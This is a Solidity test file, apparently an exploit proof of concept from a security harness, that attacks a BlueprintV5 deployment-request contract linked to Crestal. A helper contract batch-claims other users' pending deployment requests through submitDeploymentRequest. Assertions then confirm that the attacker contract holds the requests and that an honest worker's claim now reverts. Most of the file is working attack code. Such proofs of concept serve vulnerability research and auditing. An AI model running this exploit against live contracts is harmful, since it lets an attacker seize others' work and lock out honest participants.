// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract BatchClaimer_108_L15_r1 {
    BlueprintV5 public immutable blueprint;

    constructor(BlueprintV5 _blueprint) {
        blueprint = _blueprint;
    }

    function claimAll(bytes32[] calldata projectIds, bytes32[] calldata requestIds) external {
        for (uint256 i = 0; i < projectIds.length; i++) {
            blueprint.submitDeploymentRequest(projectIds[i], requestIds[i]);
        }
    }
}

contract Exploit_108_L15_r1 is ExhibitHarness {
    function _createRequest(address user, bytes32 pid, string memory proposal)
        private
        returns (bytes32 reqId)
    {
        vm.prank(user);
        reqId = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, "https://app.crestal.network");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        bytes32 pid1 = bytes32(uint256(0x1001));
        bytes32 pid2 = bytes32(uint256(0x1002));
        bytes32 pid3 = bytes32(uint256(0x1003));

        bytes32 req1 = _createRequest(address(0xB0B1), pid1, "proposal-1");
        bytes32 req2 = _createRequest(address(0xB0B2), pid2, "proposal-2");
        bytes32 req3 = _createRequest(address(0xB0B3), pid3, "proposal-3");

        address honestWorker = address(0xBEEF);

        vm.prank(honestWorker);
        bool okBefore = _probe(
            "honestWorkerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        assertTrue(okBefore, "honest claim before attack failed");

        address attacker = address(0xA77AC);
        vm.prank(attacker);
        BatchClaimer_108_L15_r1 claimer = new BatchClaimer_108_L15_r1(blueprint);

        bytes32[] memory pids = new bytes32[](2);
        bytes32[] memory reqs = new bytes32[](2);
        pids[0] = pid2;
        pids[1] = pid3;
        reqs[0] = req2;
        reqs[1] = req3;

        vm.prank(attacker);
        claimer.claimAll(pids, reqs);

        (, address assignedWorker) = blueprint.requestDeploymentStatus(req2);
        assertEq(assignedWorker, address(claimer), "attacker contract did not claim request");

        vm.prank(honestWorker);
        bool okAfter = _probe(
            "honestWorkerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        assertFalse(okAfter, "honest claim after attack should revert");
    }
}
